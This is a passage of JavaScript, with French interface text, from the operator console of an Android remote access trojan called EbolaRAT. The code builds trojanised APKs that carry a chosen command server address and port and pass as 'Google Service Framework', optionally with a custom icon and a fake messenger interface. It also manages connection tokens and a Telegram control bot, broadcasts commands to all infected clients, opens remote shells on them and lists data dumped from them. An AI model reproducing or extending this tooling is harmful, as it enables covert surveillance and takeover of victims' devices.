      if (/\.png$/i.test(file.name || '')) mime = 'image/png';
      else if (/\.jpe?g$/i.test(file.name || '')) mime = 'image/jpeg';
    }
    if (mime !== 'image/png' && mime !== 'image/jpeg') {
      toast('Icône invalide : choisissez un fichier PNG ou JPG.', 'error');
      resetBuildIcon();
      return;
    }
    if (file.size > 8 * 1024 * 1024) {
      toast('Icône trop volumineuse (8 Mo maximum).', 'error');
      resetBuildIcon();
      return;
    }
    buildUploading = true;
    updateBuildSubmitState();
    el('build-icon-status').textContent = 'Envoi de l’icône…';
    try {
      const res = await fetch('/api/build/icon', {
        method: 'POST',
        credentials: 'same-origin',
        headers: { 'X-Requested-With': 'ebola-console', 'Content-Type': mime },
        body: file,
      });
      let data = null;
      try {
        data = await res.json();
      } catch (err) {
        data = null;
      }
      if (res.status === 401) throw new Error('Authentification requise : rechargez la page.');
      if (!res.ok || !data || data.ok !== true) {
        throw new Error((data && data.error) || `Erreur HTTP ${res.status}`);
      }
      buildIconToken = data.token;
      el('build-icon-img').src = data.url;
      el('build-icon-preview').hidden = false;
      el('btn-icon-remove').hidden = false;
      el('build-icon-status').textContent = `${file.name} · ${formatBytes(file.size)}`;
    } catch (err) {
      resetBuildIcon();
      toast(err.message, 'error');
    } finally {
      buildUploading = false;
      updateBuildSubmitState();
    }
  }

  function renderBuildAvailability(data) {
    const availability = data.availability || {};
    const sig = JSON.stringify(availability);
    if (sig === buildAvailabilitySig) return;
    buildAvailabilitySig = sig;
    const box = el('build-availability');
    box.textContent = '';
    const chips = [
      ['Projet Android', availability.project],
      ['Script de build', availability.cli],
      ['Gradle', availability.gradle],
      ['Java', availability.java],
      ['SDK Android', availability.sdk],
    ];
    for (const [label, ok] of chips) {
      box.appendChild(makeEl('span', `chip ${ok ? 'ok' : 'warn'}`, `${label} : ${ok ? 'OK' : 'absent'}`));
    }
    const note = el('build-availability-note');
    if (availability.legacy) {
      note.hidden = false;
      note.textContent = 'Compiled_apk est présent : la compilation avec nom, icône et UI nécessite le projet Gradle Android_Code. Retirez ou renommez Compiled_apk.';
    } else if (!availability.supported) {
      note.hidden = false;
      note.textContent = 'Compilation indisponible : Android_Code ou ebolarat.py est introuvable sur cette machine.';
    } else if (!availability.sdk || !availability.java) {
      note.hidden = false;
      note.textContent = 'Prérequis incomplets : installez le JDK 17 et le SDK Android (ANDROID_HOME) sur la machine qui exécute le bot, sinon Gradle échouera.';
    } else {
      note.hidden = true;
      note.textContent = '';
    }
  }

  function renderBuildJob(data) {
    const job = data.job;
    const empty = el('build-job-empty');
    const live = el('build-job-live');
    const badge = el('build-job-badge');
    if (!job) {
      empty.hidden = false;
      live.hidden = true;
      badge.textContent = 'Aucune';
      badge.className = 'pill pill-off';
      buildJobRenderKey = '';
      buildLogText = '';
      updateBuildSubmitState();
      return;
    }
    empty.hidden = true;
    live.hidden = false;

    const key = `${job.id}|${job.status}`;
    const newJob = key !== buildJobRenderKey;
    if (newJob) {
      buildJobRenderKey = key;
      const statusMap = {
        running: ['En cours', 'pill pill-active'],
        success: ['Réussi', 'pill pill-on'],
        error: ['Échec', 'pill pill-error'],
      };
      const [badgeLabel, badgeClass] = statusMap[job.status] || ['—', 'pill pill-off'];
      badge.textContent = badgeLabel;
      badge.className = badgeClass;

      const banner = el('build-job-banner');
      if (job.status === 'running') {
        banner.className = 'banner banner-info';
        banner.textContent = 'Compilation en cours… Vous pouvez continuer à utiliser les autres onglets.';
      } else if (job.status === 'success') {
        banner.className = 'banner banner-ok';
        banner.textContent = `APK prêt : ${job.output_name || 'fichier.apk'}`;
      } else {
        banner.className = 'banner banner-error';
        banner.textContent = job.error || 'La compilation a échoué. Consultez le journal.';
      }

      const meta = el('build-job-meta');
      meta.textContent = '';
      const params = job.params || {};
      const rows = [
        ['IP / hôte', params.ip || '—', true],
        ['Port', String(params.port ?? '—'), true],
        ['Application', params.app_name || 'Google Service Framework (défaut)', false],
        ['Fichier APK', params.apk_name || '—', true],
        ['Interface', params.ui === 'messenger' ? 'Fausse messagerie' : 'Classique', false],
        ['Icône', params.icon ? 'Personnalisée' : 'Par défaut', false],
        ['Token', params.token_set ? 'Défini' : 'Aucun', false],
      ];
      if (job.status === 'success') {
        rows.push(['Taille', formatBytes(job.output_size || 0), false]);
        if (job.sha256) rows.push(['SHA-256', job.sha256, true, true]);
      }
      rows.push(['Début', formatDate(job.started_at), false]);
      if (job.finished_at) rows.push(['Fin', formatDate(job.finished_at), false]);
      for (const [label, value, mono, wide] of rows) {
        const row = makeEl('div', `meta-row${wide ? ' wide' : ''}`);
        row.appendChild(makeEl('dt', '', label));
        row.appendChild(makeEl('dd', mono ? 'mono' : '', value));
        meta.appendChild(row);
      }

      const actions = el('build-job-actions');
      if (job.status === 'success' && job.output_url) {
        actions.hidden = false;
        const link = el('build-download');
        link.href = job.output_url;
        link.setAttribute('download', job.output_name || 'apk');
        el('build-output-size').textContent = `${job.output_name || 'APK'} · ${formatBytes(job.output_size || 0)}`;
      } else {
        actions.hidden = true;
      }
    }

    const logEl = el('build-log');
    const text = job.log || (job.status === 'running' ? 'Démarrage de la compilation…' : '(aucune sortie)');
    if (text !== buildLogText) {
      const stick = nearBottom(logEl);
      buildLogText = text;
      logEl.textContent = text;
      if (newJob || (job.status === 'running' && stick)) scrollToBottom(logEl);
    }
    updateBuildSubmitState();
  }

  function renderBuildArtifacts(artifacts) {
    const list = artifacts || [];
    const sig = JSON.stringify(list.map((file) => [file.name, file.size, file.mtime]));
    if (sig === buildArtifactsSig) return;
    buildArtifactsSig = sig;
    const box = el('build-artifacts');
    box.textContent = '';
    el('build-artifacts-empty').hidden = list.length > 0;
    for (const file of list) {
      const row = makeEl('div', 'artifact-row');
      const info = makeEl('div', 'artifact-info');
      info.appendChild(makeEl('span', 'artifact-name', file.name));
      info.appendChild(makeEl('span', 'artifact-sub', `${formatBytes(file.size)} · ${formatDate(file.mtime)}`));
      row.appendChild(info);
      const link = makeEl('a', 'btn', 'Télécharger');
      link.href = file.url;
      link.setAttribute('download', file.name);
      row.appendChild(link);
      box.appendChild(row);
    }
  }

  function stopBuildPolling() {
    if (buildTimer) {
      window.clearTimeout(buildTimer);
      buildTimer = null;
    }
  }

  async function refreshBuild() {
    stopBuildPolling();
    if (view !== 'build' || buildFetching) return;
    buildFetching = true;
    let running = false;
    try {
      const data = await api('/api/build/state');
      buildState = data;
      renderBuildAvailability(data);
      renderBuildJob(data);
      renderBuildArtifacts(data.artifacts || []);
      running = !!data.building;
    } catch (err) {
      /* silencieux : l'indicateur global de connexion signale deja les coupures */
    } finally {
      buildFetching = false;
      if (view === 'build') {
        buildTimer = window.setTimeout(refreshBuild, running ? 1200 : 4000);
      }
    }
  }

  // --- tokens partages (generation + historique + .env) --------------------
  function updateServerTokenIndicator() {
    const value = activeServerToken || '';
    el('build-token-active').textContent = value || 'aucun (serveur sans token)';
    el('build-token-active').title = value || '';
    el('btn-token-clear').hidden = !value;
  }

  function renderTokenHistory(tokens) {
    const list = Array.isArray(tokens) ? tokens : [];
    buildTokens = list;
    const sig = JSON.stringify([activeServerToken, list.map((item) => [
      item.id, item.token, item.uses, item.last_used_at, item.last_build,
    ])]);
    if (sig === tokenHistorySig) return;
    tokenHistorySig = sig;
    const box = el('build-token-history');
    box.textContent = '';
    el('build-token-count').textContent = String(list.length);
    el('build-token-empty').hidden = list.length > 0;
    const current = el('build-token').value.trim();
    for (const entry of list) {
      const isServer = !!activeServerToken && entry.token === activeServerToken;
      const row = makeEl('div', `token-entry${entry.token === current ? ' is-active' : ''}${isServer ? ' is-server' : ''}`);
      row.appendChild(makeEl('span', 'token-value', entry.token));
      const actions = makeEl('div', 'token-actions');
      for (const [action, actionLabelText, cls] of [
        ['use', 'Utiliser', 'btn'],
        ['copy', 'Copier', 'btn'],
        ['delete', 'Supprimer', 'btn btn-danger'],
      ]) {
        const btn = makeEl('button', cls, actionLabelText);
        btn.type = 'button';
        btn.dataset.tokenAction = action;
        btn.dataset.tokenId = entry.id;
        actions.appendChild(btn);
      }
      row.appendChild(actions);
      let metaText;
      if (entry.uses > 0) {
        const parts = [`utilisé ${entry.uses}×`];
        if (entry.last_used_at) parts.push(`dernier : ${formatDate(entry.last_used_at)}`);
        if (entry.last_build) parts.push(entry.last_build);
        metaText = parts.join(' · ');
      } else {
        metaText = `généré le ${formatDate(entry.created_at)}`;
      }
      if (isServer) metaText = `SERVEUR ACTIF · ${metaText}`;
      row.appendChild(makeEl('span', 'token-meta', metaText));
      box.appendChild(row);
    }
  }

  async function refreshTokens() {
    try {
      const data = await api('/api/tokens');
      activeServerToken = data.active_token || '';
      updateServerTokenIndicator();
      tokenHistorySig = '';
      renderTokenHistory(data.tokens || []);
    } catch (err) {
      /* historique secondaire : silencieux */
    }
  }

  async function generateToken(btn) {
    if (!btn || btn.disabled) return;
    const warning = 'Générer un nouveau token et l’appliquer au serveur ?\n\n'
      + 'Il sera écrit dans EBOLARAT_TOKEN (.env). Les APK qui ne contiennent pas ce token '
      + 'ne pourront plus se reconnecter après leur prochaine reconnexion.';
    if (!window.confirm(warning)) return;
    btn.disabled = true;
    try {
      const data = await api('/api/tokens/generate', { method: 'POST', body: {} });
      const entry = data.token || {};
      activeServerToken = data.active_token || entry.token || '';
      el('build-token').value = entry.token || '';
      tokenHistorySig = '';
      await refreshTokens();
      updateServerTokenIndicator();
      el('build-token').focus();
      toast(data.message || 'Token généré et appliqué au serveur.', 'success');
    } catch (err) {
      toast(err.message, 'error');
    } finally {
      btn.disabled = false;
    }
  }

  async function deleteToken(entry) {
    if (!entry) return;
    if (!window.confirm('Supprimer ce token de l’historique ? Les APK déjà compilés avec restent inchangés.')) return;
    try {
      await api(`/api/tokens/${encodeURIComponent(entry.id)}`, { method: 'DELETE' });
      tokenHistorySig = '';
      await refreshTokens();
      toast('Token supprimé de l’historique.', 'success');
    } catch (err) {
      toast(err.message, 'error');
    }
  }

  async function useTokenFromHistory(entry) {
    if (entry.token !== activeServerToken) {
      const warning = 'Définir ce token comme token actif du serveur ?\n\n'
        + 'Il sera écrit dans EBOLARAT_TOKEN (.env) et appliqué immédiatement. '
        + 'Les APK sans ce token ne pourront plus se reconnecter après leur prochaine reconnexion.';
      if (!window.confirm(warning)) return;
      try {
        const data = await api('/api/tokens/activate', {
          method: 'POST', body: { token: entry.token },
        });
        activeServerToken = data.active_token || entry.token;
      } catch (err) {
        toast(err.message, 'error');
        return;
      }
    }
    el('build-token').value = entry.token;
    tokenHistorySig = '';
    await refreshTokens();
    updateServerTokenIndicator();
    el('build-token').focus();
    toast('Token actif du serveur repris dans le formulaire.', 'success');
  }

  async function clearServerToken() {
    const warning = 'Retirer le token actif du serveur ?\n\n'
      + 'EBOLARAT_TOKEN sera vidé dans .env : les clients pourront se reconnecter sans token '
      + 'jusqu’à ce qu’un nouveau token soit défini.';
    if (!window.confirm(warning)) return;
    try {
      const data = await api('/api/tokens/clear', { method: 'POST', body: {} });
      activeServerToken = '';
      await refreshTokens();
      updateServerTokenIndicator();
      toast(data.message || 'Token retiré du serveur.', 'success');
    } catch (err) {
      toast(err.message, 'error');
    }
  }

  // --- bot Telegram supervise ----------------------------------------------
  function renderBotState(data) {
    const available = data.available !== false;
    const status = data.status || {};
    const running = available && !!status.running;
    const statusMap = {
      running: ['En marche', 'pill pill-on', 'dot-on'],
      stopping: ['Arrêt…', 'pill pill-active', 'dot-on'],
      error: ['Erreur', 'pill pill-error', 'dot-warn'],
      stopped: ['Arrêté', 'pill pill-off', 'dot-off'],
    };
    let [label, pillClass, dotClass] = statusMap[status.status] || ['Arrêté', 'pill pill-off', 'dot-off'];
    if (!available) {
      label = 'Mode intégré';
      pillClass = 'pill pill-off';
      dotClass = 'dot-off';
    }
    for (const id of ['ov-bot-pill', 'bot-pill']) {
      const pill = el(id);
      pill.textContent = label;
      pill.className = pillClass;
    }
    const navDot = el('nav-bot-dot');
    navDot.className = `dot ${dotClass}`;
    navDot.title = available ? `Bot Telegram : ${label}` : 'Bot Telegram : mode intégré';

    const note = el('bot-note');
    if (!available) {
      const reason = data.reason || 'Pilotage du bot Telegram indisponible dans ce mode.';
      el('ov-bot-desc').textContent = reason;
      note.hidden = false;
      note.className = 'banner banner-warn';
      note.textContent = reason;
    } else {
      el('ov-bot-desc').textContent = running
        ? 'Le bot Telegram tourne et pilote les mêmes clients que cette console.'
        : 'Interface secondaire : démarrez ou arrêtez le bot séparément du serveur de commandes.';
      const errorText = status.error || '';
      if (errorText) {
        note.hidden = false;
        note.className = 'banner banner-error';
        note.textContent = errorText;
      } else {
        note.hidden = true;
        note.textContent = '';
      }
    }

    const usable = available && !botActionBusy;
    const stopping = status.status === 'stopping';
    for (const btn of $$('.bot-action')) {
      const action = btn.dataset.botAction;
      if (action === 'start') btn.disabled = !usable || running || stopping;
      else if (action === 'stop') btn.disabled = !usable || !running;
      else btn.disabled = !usable || stopping;
      btn.title = available ? '' : (data.reason || '');
    }

    const key = !available
      ? 'direct'
      : `${status.status || 'stopped'}|${status.pid || ''}|${status.started_at || ''}|${status.finished_at || ''}|${status.exit_code ?? ''}|${status.error || ''}`;
    if (key !== botMetaKey) {
      botMetaKey = key;
      const meta = el('bot-meta');
      meta.textContent = '';
      if (available) {
        const rows = [
          ['PID', status.pid ? String(status.pid) : '—', true],
          ['Démarré', status.started_at ? formatDate(status.started_at) : '—', false],
          ['Fin', status.finished_at ? formatDate(status.finished_at) : '—', false],
          ['Code de sortie', (status.status === 'error' && status.exit_code !== null && status.exit_code !== undefined) ? String(status.exit_code) : '—', true],
        ];
        if (status.error) rows.push(['Erreur', status.error, false, true]);
        for (const [rowLabel, value, mono, wide] of rows) {
          const row = makeEl('div', `meta-row${wide ? ' wide' : ''}`);
          row.appendChild(makeEl('dt', '', rowLabel));
          row.appendChild(makeEl('dd', mono ? 'mono' : '', value));
          meta.appendChild(row);
        }
      } else {
        meta.appendChild(makeEl('div', 'hint', 'Le bot Telegram est lancé dans le même processus que la console : utilisez ebolarat_web.py pour le superviser.'));
      }
    }

    const logEl = el('bot-log');
    let text = '';
    if (!available) text = '(mode intégré : pas de journal séparé)';
    else text = status.log || (running ? 'Démarrage du bot Telegram…' : '(aucun journal)');
    if (text !== botLogText) {
      const stick = nearBottom(logEl);
      botLogText = text;
      logEl.textContent = text;
      if (!running || stick) scrollToBottom(logEl);
    }
  }

  function stopBotPolling() {
    if (botTimer) {
      window.clearTimeout(botTimer);
      botTimer = null;
    }
  }

  async function refreshBot() {
    stopBotPolling();
    if (!(view === 'overview' || view === 'bot') || botFetching) return;
    botFetching = true;
    let active = false;
    try {
      const data = await api('/api/bot/state');
      botState = data;
      renderBotState(data);
      const status = data.status || {};
      active = !!(status.running || status.status === 'stopping');
    } catch (err) {
      /* silencieux : l'indicateur global de connexion signale deja les coupures */
    } finally {
      botFetching = false;
      if (view === 'overview' || view === 'bot') {
        botTimer = window.setTimeout(refreshBot, active ? 1500 : 4000);
      }
    }
  }

  async function botAction(action, btn) {
    if (!btn || btn.disabled || botActionBusy) return;
    if (action === 'stop' && !window.confirm('Arrêter le bot Telegram ? Le serveur de commandes et la console web resteront actifs.')) return;
    if (action === 'restart' && !window.confirm('Redémarrer le bot Telegram ?')) return;
    botActionBusy = true;
    for (const other of $$('.bot-action')) other.disabled = true;
    try {
      const res = await api(`/api/bot/${action}`, { method: 'POST', body: {} });
      toast(res.message || 'Commande exécutée.', 'success');
    } catch (err) {
      toast(err.message, 'error');
    } finally {
      botActionBusy = false;
      refreshBot();
    }
  }

  // --- navigation / vues ---------------------------------------------------
  function scrollActiveFeed() {
    if (view === 'overview') scrollToBottom(el('feed-global'));
    if (view === 'client') {
      if (activeTab === 'conversation') scrollToBottom(el('feed-client'));
      else scrollToBottom(el('shell-output'));
    }
  }

  function setView(next) {
    view = next;
    if (view !== 'build') stopBuildPolling();
    if (view !== 'overview' && view !== 'bot') stopBotPolling();
    el('view-overview').hidden = view !== 'overview';
    el('view-files').hidden = view !== 'files';
    el('view-client').hidden = view !== 'client';
    el('view-build').hidden = view !== 'build';
    el('view-bot').hidden = view !== 'bot';
    el('nav-overview').classList.toggle('is-active', view === 'overview');
    el('nav-files').classList.toggle('is-active', view === 'files');
    el('nav-build').classList.toggle('is-active', view === 'build');
    el('nav-bot').classList.toggle('is-active', view === 'bot');
    lastClientsSig = '';
    if (view === 'overview') {
      renderClientList(true);
      rebuildGlobalFeed();
      refreshBot();
    } else if (view === 'files') {
      renderClientList(true);
      loadFiles();
    } else if (view === 'build') {
      renderClientList(true);
      refreshBuild();
      refreshTokens();
    } else if (view === 'bot') {
      renderClientList(true);
      refreshBot();
    } else {
      updateClientHeader();
      updateActionAvailability();
      rebuildClientFeed();
      rebuildShellOutput();
      renderClientList(true);
      scrollActiveFeed();
    }
  }

  function setTab(tab) {
    activeTab = tab === 'shell' ? 'shell' : 'conversation';
    const conversation = activeTab === 'conversation';
    el('tab-conversation').classList.toggle('is-active', conversation);
    el('tab-conversation').setAttribute('aria-selected', String(conversation));
    el('tab-shell').classList.toggle('is-active', !conversation);
    el('tab-shell').setAttribute('aria-selected', String(!conversation));
    el('panel-conversation').hidden = !conversation;
    el('panel-shell').hidden = conversation;
    if (conversation) {
      rebuildClientFeed();
    } else {
      rebuildShellOutput();
      updateShellPanel();
      const session = currentSession();
      if (session && session.shell) el('shell-input').focus();
    }
  }

  async function selectClient(sessionId, clientId) {
    if (!sessionId) return;
    try {
      await api(`/api/sessions/${encodeURIComponent(sessionId)}/select`, {
        method: 'POST', body: {},
      });
    } catch (err) {
      toast(err.message, 'error');
      pollNow();
      return;
    }
    if (selectedClientId !== clientId) {
      selectedClientId = clientId;
      activeTab = 'conversation';
      lastShellOn = null;
      el('label-form').hidden = true;
      setTab('conversation');
    }
    setView('client');
    pollNow();
  }

  // --- commandes -----------------------------------------------------------
  async function runCommand(session, command, opts = {}) {
    if (!session || !session.session_id) throw new Error('Client hors ligne.');
    const res = await api(`/api/sessions/${encodeURIComponent(session.session_id)}/command`, {
      method: 'POST', body: { command },
    });
    if (!opts.silent) {
      toast(res.message || 'Commande envoyée.', res.queued ? 'info' : 'success');
    }
    return res;
  }

  // --- polling -------------------------------------------------------------
  function schedulePoll(delay) {
    if (pollTimer) window.clearTimeout(pollTimer);
    pollTimer = window.setTimeout(() => {
      pollTimer = null;
      poll();
    }, delay);
  }

  function pollNow() {
    kickRequested = true;
    if (!polling) {
      if (pollTimer) {
        window.clearTimeout(pollTimer);
        pollTimer = null;
      }
      poll();
    }
  }

  function setConnection(ok, text) {
    el('conn-state').classList.toggle('is-off', !ok);
    el('conn-text').textContent = text;
    el('conn-banner').hidden = ok;
  }

  function applyState() {
    updateHeader();
    renderClientList();
    const session = currentSession();
    const shellNow = !!(session && session.shell);
    if (shellNow !== lastShellOn) {
      lastShellOn = shellNow;
      rebuildShellOutput();
      if (view === 'client') updateShellPanel();
    }
    if (view === 'client') {
      updateClientHeader();
      updateActionAvailability();
    } else if (view === 'files') {
      const sig = `${state.server.dumps_files}:${state.server.dumps_size_bytes}`;
      if (sig !== lastFilesSig) loadFiles();
    }
  }

  async function poll() {
    if (polling) return;
    if (document.hidden) {
      schedulePoll(POLL_MS);
      return;
    }
    polling = true;
    try {
      const st = await api('/api/state');
      state = st;
      rememberClients(st.sessions);
      let batch = null;
      try {
        batch = await api(`/api/events?after=${lastEventId}`);
      } catch (err) {
        batch = null;
      }
      if (batch) {
        if (batch.last_id < lastEventId) {
          events = [];
          seenIds.clear();
          lastEventId = 0;
          const initial = await api('/api/events?after=0');
          ingestEvents(initial);
          lastEventId = initial.last_id || 0;
          if (view === 'overview') rebuildGlobalFeed();
          if (view === 'client') {
            rebuildClientFeed();
            rebuildShellOutput();
          }
        } else {
          ingestEvents(batch);
          lastEventId = Math.max(lastEventId, batch.last_id || 0);
        }
      }
      failures = 0;
      setConnection(true, 'À jour');
      if (!booted) {
        booted = true;
        el('boot').classList.add('is-hidden');
        window.setTimeout(() => {
          if (el('boot')) el('boot').remove();
        }, 300);
        applyState();
        setView(view);
      } else {
        applyState();
      }
    } catch (err) {
      failures += 1;
      setConnection(false, failures > 1 ? 'Hors ligne' : 'Reconnexion…');
      if (!booted) {
        el('boot').textContent = 'Connexion à la console impossible — nouvelle tentative…';
      }
    } finally {
      polling = false;
      const delay = kickRequested ? 200 : (failures ? 4000 : POLL_MS);
      kickRequested = false;
      schedulePoll(delay);
    }
  }

  // --- actions serveur -----------------------------------------------------
  async function serverAction(action, btn) {
    if (!btn || btn.dataset.busy === '1') return;
    if (action === 'stop' && !window.confirm('Arrêter le serveur TCP ? Les clients seront déconnectés et se reconnecteront au redémarrage.')) return;
    if (action === 'restart' && !window.confirm('Redémarrer le serveur TCP ? Les clients seront brièvement déconnectés.')) return;
    setBusy(btn, true);
    try {
      const res = await api(`/api/server/${action}`, { method: 'POST', body: {} });
      toast(res.message || 'Commande exécutée.', 'success');
    } catch (err) {
      toast(err.message, 'error');
    } finally {
      setBusy(btn, false);
      if (state) updateHeader();
      pollNow();
    }
  }

  // --- evenements DOM ------------------------------------------------------
  function bindEvents() {
    el('btn-srv-start').addEventListener('click', (e) => serverAction('start', e.currentTarget));
    el('btn-srv-stop').addEventListener('click', (e) => serverAction('stop', e.currentTarget));
    el('btn-srv-restart').addEventListener('click', (e) => serverAction('restart', e.currentTarget));

    el('nav-overview').addEventListener('click', () => {
      selectedClientId = null;
      lastShellOn = null;
      el('label-form').hidden = true;
      setView('overview');
    });
    el('nav-files').addEventListener('click', () => setView('files'));
    el('btn-files-refresh').addEventListener('click', () => loadFiles());

    el('client-search').addEventListener('input', () => renderClientList(true));
    el('client-list').addEventListener('click', (e) => {
      const btn = e.target.closest('.client-item');
      if (!btn) return;
      selectClient(btn.dataset.sessionId, btn.dataset.clientId);
    });

    el('broadcast-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      const input = el('broadcast-input');
      const btn = el('broadcast-send');
      const command = input.value.trim();
      if (!command) {
        input.focus();
        return;
      }
      if (!window.confirm(`Envoyer « ${command} » à tous les clients actifs ?`)) return;
      setBusy(btn, true);
      try {
        const res = await api('/api/broadcast', { method: 'POST', body: { command } });
        toast(res.message || 'Commande diffusée.', res.sent > 0 ? 'success' : 'info');
        input.value = '';
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        btn.disabled = false;
        pollNow();
      }
    });

    el('tab-conversation').addEventListener('click', () => setTab('conversation'));
    el('tab-shell').addEventListener('click', () => setTab('shell'));

    el('raw-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      const input = el('raw-input');
      const btn = el('raw-send');
      const command = input.value.trim();
      if (!command) {
        input.focus();
        return;
      }
      const session = usableSession();
      if (!session) {
        toast(currentSession() ? 'Mode shell actif : utilisez l’onglet Shell.' : 'Client hors ligne.', 'error');
        return;
      }
      setBusy(btn, true);
      input.disabled = true;
      try {
        await runCommand(session, command);
        input.value = '';
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        updateActionAvailability();
        pollNow();
        if (!input.disabled) input.focus();
      }
    });

    el('btn-label-edit').addEventListener('click', showLabelForm);
    el('btn-label-cancel').addEventListener('click', hideLabelForm);
    el('label-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      const session = currentSession();
      if (!session) {
        toast('Client hors ligne.', 'error');
        return;
      }
      const label = el('label-input').value.trim();
      if (!/^[A-Za-z][A-Za-z0-9_-]{0,31}$/.test(label)) {
        toast('Nom invalide : commencez par une lettre, puis lettres, chiffres, _ ou - (32 max).', 'error');
        el('label-input').focus();
        return;
      }
      try {
        const res = await api(`/api/sessions/${encodeURIComponent(session.session_id)}/label`, {
          method: 'POST', body: { label },
        });
        toast(res.message || 'Nom enregistré.', 'success');
        el('label-form').hidden = true;
        updateClientHeader();
        pollNow();
      } catch (err) {
        toast(err.message, 'error');
      }
    });

    el('btn-label-clear').addEventListener('click', async () => {
      const info = currentClient();
      if (!info || !info.label) return;
      if (!window.confirm(`Retirer le nom « ${info.label} » ?`)) return;
      try {
        const res = await api(`/api/labels/${encodeURIComponent(info.label)}`, { method: 'DELETE' });
        toast(res.message || 'Nom retiré.', 'success');
        pollNow();
      } catch (err) {
        toast(err.message, 'error');
      }
    });

    el('btn-disconnect').addEventListener('click', async (e) => {
      const session = currentSession();
      if (!session) return;
      const info = currentClient();
      if (!window.confirm(`Déconnecter ${clientName(info)} ? Le client se reconnectera automatiquement.`)) return;
      const btn = e.currentTarget;
      setBusy(btn, true);
      try {
        const res = await api(`/api/sessions/${encodeURIComponent(session.session_id)}/disconnect`, {
          method: 'POST', body: {},
        });
        toast(res.message || 'Client déconnecté.', 'success');
        selectedClientId = null;
        lastShellOn = null;
        el('label-form').hidden = true;
        setView('overview');
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        pollNow();
      }
    });

    el('actions-card').addEventListener('click', async (e) => {
      const btn = e.target.closest('button.action');
      if (!btn || btn.disabled) return;
      const session = usableSession();
      if (!session) {
        toast('Client indisponible.', 'error');
        return;
      }
      let command = btn.dataset.command || '';
      if (!command) return;
      if (btn.dataset.argInput) {
        const input = $(btn.dataset.argInput);
        const raw = (input.value || '').trim();
        if (!/^\d+$/.test(raw)) {
          toast('Valeur numérique attendue.', 'error');
          input.focus();
          return;
        }
        const value = Number(raw);
        const min = btn.dataset.argMin !== undefined ? Number(btn.dataset.argMin) : null;
        const max = btn.dataset.argMax !== undefined ? Number(btn.dataset.argMax) : null;
        if (min !== null && value < min) {
          toast(`Valeur minimale : ${min}.`, 'error');
          input.focus();
          return;
        }
        if (max !== null && value > max) {
          toast(`Valeur maximale : ${max}.`, 'error');
          input.focus();
          return;
        }
        command = `${command} ${value}`;
      }
      setBusy(btn, true);
      try {
        await runCommand(session, command);
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        updateActionAvailability();
        pollNow();
      }
    });

    el('btn-shell-enter').addEventListener('click', async () => {
      const session = currentSession();
      if (!session) return;
      const btn = el('btn-shell-enter');
      setBusy(btn, true);
      try {
        await runCommand(session, 'shell', { silent: true });
        toast('Mode shell activé.', 'success');
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        pollNow();
      }
    });

    el('btn-shell-exit').addEventListener('click', async () => {
      const session = currentSession();
      if (!session) return;
      const btn = el('btn-shell-exit');
      setBusy(btn, true);
      try {
        await runCommand(session, 'exit', { silent: true });
        toast('Sortie du shell.', 'info');
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        pollNow();
      }
    });

    el('shell-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      const input = el('shell-input');
      const btn = el('shell-send');
      const command = input.value.trim();
      if (!command) {
        input.focus();
        return;
      }
      const session = currentSession();
      if (!session || !session.shell) {
        toast('Le mode shell n’est pas actif.', 'error');
        return;
      }
      setBusy(btn, true);
      input.disabled = true;
      try {
        await runCommand(session, command, { silent: true });
        input.value = '';
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        setBusy(btn, false);
        updateShellPanel();
        pollNow();
        if (!input.disabled) input.focus();
      }
    });

    el('nav-build').addEventListener('click', () => setView('build'));
    el('nav-bot').addEventListener('click', () => setView('bot'));
    el('btn-bot-refresh').addEventListener('click', () => refreshBot());
    el('btn-bot-open').addEventListener('click', () => setView('bot'));
    document.addEventListener('click', (e) => {
      const btn = e.target.closest('.bot-action');
      if (btn) botAction(btn.dataset.botAction, btn);
    });
    el('btn-build-refresh').addEventListener('click', () => refreshBuild());
    el('btn-token-generate').addEventListener('click', (e) => generateToken(e.currentTarget));
    el('btn-token-clear').addEventListener('click', () => clearServerToken());
    el('build-token').addEventListener('input', () => {
      tokenHistorySig = '';
      renderTokenHistory(buildTokens);
    });
    el('build-token-history').addEventListener('click', async (e) => {
      const btn = e.target.closest('button[data-token-action]');
      if (!btn) return;
      const entry = buildTokens.find((item) => item.id === btn.dataset.tokenId);
      if (!entry) return;
      const action = btn.dataset.tokenAction;
      if (action === 'use') {
        await useTokenFromHistory(entry);
      } else if (action === 'copy') {
        const ok = await copyText(entry.token);
        toast(ok ? 'Token copié.' : 'Copie impossible.', ok ? 'success' : 'error');
      } else if (action === 'delete') {
        await deleteToken(entry);
      }
    });
    for (const id of ['build-ui-messenger', 'build-ui-classic']) {
      el(id).addEventListener('change', updateBuildFormHints);
    }
    for (const id of ['build-ip', 'build-port', 'build-app-name', 'build-apk-name']) {
      el(id).addEventListener('input', updateBuildFormHints);
    }
    el('build-icon-file').addEventListener('change', () => {
      const input = el('build-icon-file');
      const file = input.files && input.files[0];
      if (file) uploadBuildIcon(file);
    });
    el('btn-icon-remove').addEventListener('click', () => resetBuildIcon());
    el('build-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      if (buildSubmitting) return;
      if (buildState && buildState.building) {
        toast('Une compilation est déjà en cours.', 'info');
        return;
      }
      if (buildState && buildState.availability && !buildState.availability.supported) {
        toast('Compilation indisponible sur cette machine.', 'error');
        return;
      }
      if (buildUploading) {
        toast('Envoi de l’icône en cours, patientez un instant.', 'info');
        return;
      }
      const form = readBuildForm();
      if (!form.ip) {
        toast('Entrez l’IP ou le nom d’hôte du serveur.', 'error');
        el('build-ip').focus();
        return;
      }
      if (!/^\d+$/.test(form.port) || Number(form.port) < 1 || Number(form.port) > 65535) {
        toast('Port invalide (1 à 65535).', 'error');
        el('build-port').focus();
        return;
      }
      const tokenValue = el('build-token').value.trim();
      if (activeServerToken && !tokenValue) {
        const warning = 'Un token est actif sur le serveur mais le champ Token est vide : '
          + 'l’APK compilé ne pourra pas se connecter. Continuer quand même ?';
        if (!window.confirm(warning)) {
          el('build-token').focus();
          return;
        }
      }
      const body = {
        ip: form.ip,
        port: Number(form.port),
